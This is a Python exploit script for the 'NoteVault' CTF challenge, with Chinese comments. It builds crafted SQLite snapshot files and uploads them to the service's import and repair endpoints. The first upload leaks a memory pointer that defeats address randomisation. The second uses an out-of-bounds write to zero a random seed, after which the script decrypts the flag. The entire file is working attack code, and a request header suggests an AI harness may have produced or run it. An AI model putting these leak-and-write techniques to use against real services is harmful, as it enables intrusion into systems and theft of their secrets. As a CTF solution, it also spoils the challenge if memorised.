#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
NoteVault (CCB XCTF) exploit

用法:
    python exp.py <BASE_URL>

流程:
    1) 构造 leak 快照 (REPAIR_PREVIEW 阶段):
       notes 表 root page 2 的三条记录满足 VFS 写路径的 0->1 触发条件；
       正文恰好占 4 个溢出页(page 3 -> A=16 -> B=32 -> C=48)，state 在读到
       page C 时从 3 走到 4。状态 3 分支把 0x1e2920 中的 flag 页指针
       (base+0x1e3e60) 拷进 page C 的 0x1c0 处，随 PREVIEW 响应泄露。
    2) 从响应 body 的固定偏移读出 leaked = base+0x1e3e60。
    3) 构造 exploit 快照 (REPAIR_COMMIT 阶段，同一 noted 进程、state=4):
       page D=70 的 V=leaked+0x1000 = base+0x1e4e60，状态 4 分支执行
       32 字节写，把 getrandom 的种子清零；随后 0x14610 用 K2 重新封装
       /app/flag 到 0x1e3e60，state -> 5，page E=512 返回该页。
    4) 用 K1 + 泄露到的 base 恢复 K2，解密 flag 页并校验 FNV32。
"""
import os
import sys
import json
import struct
import sqlite3
import base64
import tempfile
import urllib.request
import uuid

PAGE = 4096
USABLE = 4088
# 头部三元组 (schema_version, user_version, application_id) 使 h = 0x61596000，
# 于是 A=16 B=32 C=48 D=70 E=512 (h & 0xfff == 0)
S, U, AP = 1, 1754966282, 1026616948
H_EXPECT = 0x61596000
K1 = bytes.fromhex("945594db8fa772cece87badde97b5738")

MASK64 = (1 << 64) - 1
MASK32 = (1 << 32) - 1


def bswap64(x):
    return int.from_bytes(x.to_bytes(8, "little"), "big")


def rol64(x, n):
    return ((x << n) | (x >> (64 - n))) & MASK64


def ror64(x, n):
    return ((x >> n) | (x << (64 - n))) & MASK64


def rol32(x, n):
    return ((x << n) | (x >> (32 - n))) & MASK32


def ror32(x, n):
    return ((x >> n) | (x << (32 - n))) & MASK32


def fnv1a32(data):
    h = 0x811C9DC5
    for b in data:
        h = ((h ^ b) * 0x01000193) & MASK32
    return h


def fnv_pair(h, page):
    return fnv1a32((h & 0xFFFFFFFF).to_bytes(4, "big") + (page & 0xFFFFFFFF).to_bytes(4, "big"))


def prng(key16, seed):
    k0 = bswap64(int.from_bytes(key16[0:8], "little"))
    k1 = bswap64(int.from_bytes(key16[8:16], "little"))
    s = 0x4E5641554C545631
    buf = [0] * 28
    for i in range(28):
        s = (s ^ ((s << 13) & MASK64)) & MASK64
        s = (s ^ (s >> 7)) & MASK64
        s = (s ^ ((s << 17) & MASK64)) & MASK64
        x = rol64((k0 + k1 + s) & MASK64, 9)
        k0 = ((k0 >> 23) ^ x) & MASK64
        k1 = (k1 ^ k0) & MASK64
        k1 = (rol64(k1, 17) + 0x6D5A56E1) & MASK64
        buf[i] = ((k0 >> 32) ^ (k0 & MASK32) ^ (k1 & MASK32)) & MASK32
    eax = seed & MASK32
    esi = (seed >> 32) & MASK32
    for i in range(28):
        edx = buf[i]
        ecx = ((eax >> 13) ^ esi) & MASK32
        edx = (edx ^ eax) & MASK32
        edx = (edx * 0x6D5A56E1) & MASK32
        esi = edx
        edx = (edx + 0x27D4EB2F) & MASK32
        esi = rol32(esi, 7)
        edx = ror32(edx, 11)
        ecx = (ecx ^ esi) & MASK32
        esi = eax
        edx = (edx ^ ecx) & MASK32
        eax = (edx ^ 0xA5C39E71) & MASK32
    return ((eax << 32) | esi) & MASK64


def stream_xor(key16, seed, data):
    out = bytearray()
    ks = 0
    for i, b in enumerate(data):
        if i % 8 == 0:
            ks = bswap64(prng(key16, (i >> 3) ^ seed))
        out.append(b ^ ((ks >> (8 * (i % 8))) & 0xFF))
    return bytes(out)


def rv(buf, o):
    v = 0
    for k in range(9):
        c = buf[o + k]
        v = (v << 7) | (c & 0x7F)
        if c < 0x80:
            return v, o + k + 1
    raise ValueError("varint")


def make_base_db(path, body_len):
    """建一个 notes/notes_fts 的 NVDB 基底；body_len 控制溢出页数量。"""
    if os.path.exists(path):
        os.remove(path)
    c = sqlite3.connect(path)
    c.execute("PRAGMA page_size=4096")
    c.execute("PRAGMA auto_vacuum=0")
    c.execute("VACUUM")
    c.close()
    d = bytearray(open(path, "rb").read())
    d[20] = 8  # reserved = 8 -> usableSize = 4088
    struct.pack_into(">H", d, 105, USABLE)  # page1 cell content start
    open(path, "wb").write(d)

    c = sqlite3.connect(path)
    c.executescript(
        """
        CREATE TABLE notes(id INTEGER PRIMARY KEY, title TEXT NOT NULL, body BLOB NOT NULL);
        CREATE VIRTUAL TABLE notes_fts USING fts5(title, body);
        """
    )
    title = "A" * 4030
    body = b"B" * body_len
    c.execute("INSERT INTO notes(id,title,body) VALUES(?,?,?)", (1, title, body))
    c.execute("INSERT INTO notes(id,title,body) VALUES(?,?,?)", (2, "", b""))
    c.execute("INSERT INTO notes(id,title,body) VALUES(?,?,?)", (3, "", b""))
    c.execute("PRAGMA user_version=%d" % U)
    c.execute("PRAGMA application_id=%d" % AP)
    c.execute("PRAGMA schema_version=%d" % S)
    c.commit()
    c.close()

    d = bytearray(open(path, "rb").read())
    s = struct.unpack(">I", d[40:44])[0]
    u = struct.unpack(">I", d[60:64])[0]
    ap = struct.unpack(">I", d[68:72])[0]
    h = fnv1a32(s.to_bytes(4, "big") + u.to_bytes(4, "big") + ap.to_bytes(4, "big"))
    assert h == H_EXPECT, "unexpected header hash %#x" % h
    return d, h


def patch_overflow_ptr(d, nPayload, nLocal):
    p2off = PAGE
    p2 = d[p2off:p2off + PAGE]
    assert p2[0] == 0x0D
    cp = struct.unpack(">H", p2[8:10])[0]
    pv, o = rv(p2, cp)
    rid, o2 = rv(p2, o)
    assert pv == nPayload and rid == 1
    struct.pack_into(">I", p2, o2 + nLocal, 3)  # 溢出页 1 -> page 3
    d[p2off:p2off + PAGE] = p2
    return o2 - (cp)


def putpage(d, n, content):
    off = (n - 1) * PAGE
    if len(d) < off + PAGE:
        d.extend(b"\x00" * (off + PAGE - len(d)))
    assert len(content) <= PAGE
    d[off:off + PAGE] = content + b"\x00" * (PAGE - len(content))


def build_leak_snapshot(path):
    """阶段一快照: 读到 page 48 后 state=3->4，并把 flag 页指针拷进 page 48。"""
    body_len = 16339  # 4 个溢出页: 3,16,32,48；nLocal=4040
    d, h = make_base_db(path, body_len)
    A = 16 + (h & 0xF)
    B = 32 + ((h >> 4) & 0xF)
    C = 48 + ((h >> 8) & 0xF)
    D = 64 + ((h >> 12) & 0xF)
    E = 512 + (h & 0x1FF)

    # 解析 page2 cell0，得到 nPayload/nLocal/header_len
    p2 = d[PAGE:PAGE * 2]
    cp = struct.unpack(">H", p2[8:10])[0]
    pv, o = rv(p2, cp)
    rid, o2 = rv(p2, o)
    hdr_len = pv - 4030 - body_len
    maxLeaf = USABLE - 35
    minLocal = ((USABLE - 12) * 32) // 255 - 23
    if pv <= maxLeaf:
        nLocal = pv
    else:
        nLocal = minLocal + (pv - minLocal) % (USABLE - 4)
        if nLocal > maxLeaf:
            nLocal = minLocal
    patch_overflow_ptr(d, pv, nLocal)

    putpage(d, 3, bytes([0xFF, 0xFF, 0x00, 0x10]))  # 触发时清零前 2 字节 -> next=16
    putpage(d, A, (B).to_bytes(4, "big") + fnv_pair(h, A).to_bytes(4, "big") + b"A" * (PAGE - 8))
    putpage(d, B, (C).to_bytes(4, "big") + fnv_pair(h, B).to_bytes(4, "big") + b"B" * (PAGE - 8))
    putpage(d, C, (D).to_bytes(4, "big") + fnv_pair(h, C).to_bytes(4, "big") + b"\x00\x48" + b"C" * (PAGE - 10))
    if len(d) < 513 * PAGE:
        d.extend(b"\x00" * (513 * PAGE - len(d)))
    struct.pack_into(">I", d, 28, 513)
    open(path, "wb").write(d)

    local_body = nLocal - (hdr_len + 4030)          # 正文在本地页里的字节数
    leak_off = local_body + 3 * (USABLE - 4) + 0xC0 - 4
    return {"h": h, "A": A, "B": B, "C": C, "D": D, "E": E, "nLocal": nLocal,
            "nPayload": pv, "leak_off": leak_off}


def build_exploit_snapshot(path, V):
    """阶段二快照: state=4 读 page D 触发 32 字节写 + seal，随后 page E 返回 flag 页。"""
    body_len = 24507  # 6 个溢出页: 3,16,32,48,70,512；nLocal=4040
    d, h = make_base_db(path, body_len)
    A = 16 + (h & 0xF)
    B = 32 + ((h >> 4) & 0xF)
    C = 48 + ((h >> 8) & 0xF)
    D = 64 + ((h >> 12) & 0xF)
    E = 512 + (h & 0x1FF)

    p2 = d[PAGE:PAGE * 2]
    cp = struct.unpack(">H", p2[8:10])[0]
    pv, o = rv(p2, cp)
    rid, o2 = rv(p2, o)
    maxLeaf = USABLE - 35
    minLocal = ((USABLE - 12) * 32) // 255 - 23
    if pv <= maxLeaf:
        nLocal = pv
    else:
        nLocal = minLocal + (pv - minLocal) % (USABLE - 4)
        if nLocal > maxLeaf:
            nLocal = minLocal
    patch_overflow_ptr(d, pv, nLocal)

    putpage(d, 3, (16).to_bytes(4, "big"))  # 无需触发，直接 next=16
    putpage(d, A, (B).to_bytes(4, "big") + fnv_pair(h, A).to_bytes(4, "big") + b"A" * (PAGE - 8))
    putpage(d, B, (C).to_bytes(4, "big") + fnv_pair(h, B).to_bytes(4, "big") + b"B" * (PAGE - 8))
    putpage(d, C, (D).to_bytes(4, "big") + fnv_pair(h, C).to_bytes(4, "big") + b"\x00\x00" + b"C" * (PAGE - 10))
    putpage(
        d,
        D,
        (E).to_bytes(4, "big") + fnv_pair(h, D).to_bytes(4, "big")
        + V.to_bytes(8, "big") + b"\x00" * 32 + b"D" * (PAGE - 48),
    )
    if len(d) < 513 * PAGE:
        d.extend(b"\x00" * (513 * PAGE - len(d)))
    struct.pack_into(">I", d, 28, 513)
    open(path, "wb").write(d)
    return {"h": h, "A": A, "B": B, "C": C, "D": D, "E": E, "V": V}


def post_multipart(url, fields, file_field, file_path, file_name):
    boundary = "----nv" + uuid.uuid4().hex
    parts = []
    for k, v in fields.items():
        parts.append(
            ("--%s\r\nContent-Disposition: form-data; name=\"%s\"\r\n\r\n%s\r\n" % (boundary, k, v)).encode()
        )
    data = open(file_path, "rb").read()
    parts.append(
        ("--%s\r\nContent-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\n"
         "Content-Type: application/octet-stream\r\n\r\n" % (boundary, file_field, file_name)).encode()
        + data + b"\r\n"
    )
    parts.append(("--%s--\r\n" % boundary).encode())
    body = b"".join(parts)
    req = urllib.request.Request(url, data=body, method="POST")
    req.add_header("Content-Type", "multipart/form-data; boundary=%s" % boundary)
    req.add_header("X-Llm-Id", "DeepSeek-Harness")
    with urllib.request.urlopen(req, timeout=120) as resp:
        raw = resp.read()
    try:
        return json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        raise RuntimeError("non-json response: %r" % raw[:200])


def main():
    if len(sys.argv) < 2:
        print("usage: python exp.py <BASE_URL>")
        return 1
    base_url = sys.argv[1].rstrip("/")
    tmp = tempfile.mkdtemp(prefix="nv_")

    # ---------- 阶段一: 泄露 base ----------
    leak_path = os.path.join(tmp, "leak1.nvdb")
    info = build_leak_snapshot(leak_path)
    print("[*] leak snapshot built: h=%#x A=%d B=%d C=%d D=%d E=%d nPayload=%d nLocal=%d leak_off=%d"
          % (info["h"], info["A"], info["B"], info["C"], info["D"], info["E"],
             info["nPayload"], info["nLocal"], info["leak_off"]))

    resp = post_multipart(base_url + "/api/v1/workspace/import", {"repair": "1"},
                          "snapshot", leak_path, "leak1.nvdb")
    if not resp.get("ok"):
        print("[-] inspect failed:", resp)
        return 1
    session = resp["session"]
    body = base64.b64decode(resp["preview"]["body_b64"])
    assert len(body) == 16339, "unexpected preview body len %d" % len(body)
    off = info["leak_off"]
    leaked = int.from_bytes(body[off:off + 8], "big")
    assert leaked & 0xFFF == 0xE60, "leak sanity failed: %#x" % leaked
    base = leaked - 0x1E3E60
    print("[+] session=%s" % session)
    print("[+] leaked flag-page pointer = %#x -> PIE base = %#x" % (leaked, base))

    # ---------- 阶段二: 写种子并取 flag 页 ----------
    V = leaked + 0x1000  # base + 0x1e4e60 -> 清零 32 字节 getrandom 种子
    exp_path = os.path.join(tmp, "exploit2.nvdb")
    build_exploit_snapshot(exp_path, V)
    print("[*] exploit snapshot built: V=%#x" % V)

    resp2 = post_multipart(base_url + "/api/v1/workspace/import/complete",
                           {"session": session}, "snapshot", exp_path, "exploit2.nvdb")
    if not resp2.get("ok"):
        print("[-] complete failed:", resp2)
        return 1
    body2 = base64.b64decode(resp2["preview"]["body_b64"])
    h = info["h"]
    rbx = leaked  # seed 已被写 0；g80 = base+0x1e3e60；rbx = BE64(g80) = leaked
    exp_magic = (rol64(rbx, 13) ^ ((h << 32) & MASK64) ^ 0x6E76666461746132) & MASK64
    magic_bytes = exp_magic.to_bytes(8, "big")
    idx = body2.find(magic_bytes)
    if idx < 0:
        print("[-] sealed page not found, body len=%d tail=%s" % (len(body2), body2[-32:].hex()))
        print("    expected magic %#x" % exp_magic)
        return 1
    fp = body2[idx:]  # 密封块: [magic:8][len:4][fnv:4][ct]
    magic = int.from_bytes(fp[0:8], "big")
    ln = int.from_bytes(fp[8:12], "big")
    chk = int.from_bytes(fp[12:16], "big")
    assert magic == exp_magic, "magic mismatch: %#x vs %#x" % (magic, exp_magic)
    rbp = (h ^ (h << 32) ^ 0x4E5646534E415032) & MASK64
    seed1 = (rol64(rbx, 17) ^ rbp) & MASK64
    A1 = prng(K1, seed1)
    seed2 = (rbp ^ ror64(rbx, 23) ^ 0xA5C39E71D36B4C21) & MASK64
    A2 = prng(K1, seed2)
    K2 = A1.to_bytes(8, "big") + A2.to_bytes(8, "big")
    pt = stream_xor(K2, magic, fp[16:16 + ln])
    assert fnv1a32(pt) == chk, "flag fnv mismatch"
    try:
        flag = pt.decode()
    except Exception:
        flag = repr(pt)
    print("[+] sealed len=%d chk=%#x" % (ln, chk))
    print("flag:", flag)
    return 0


if __name__ == "__main__":
    sys.exit(main())
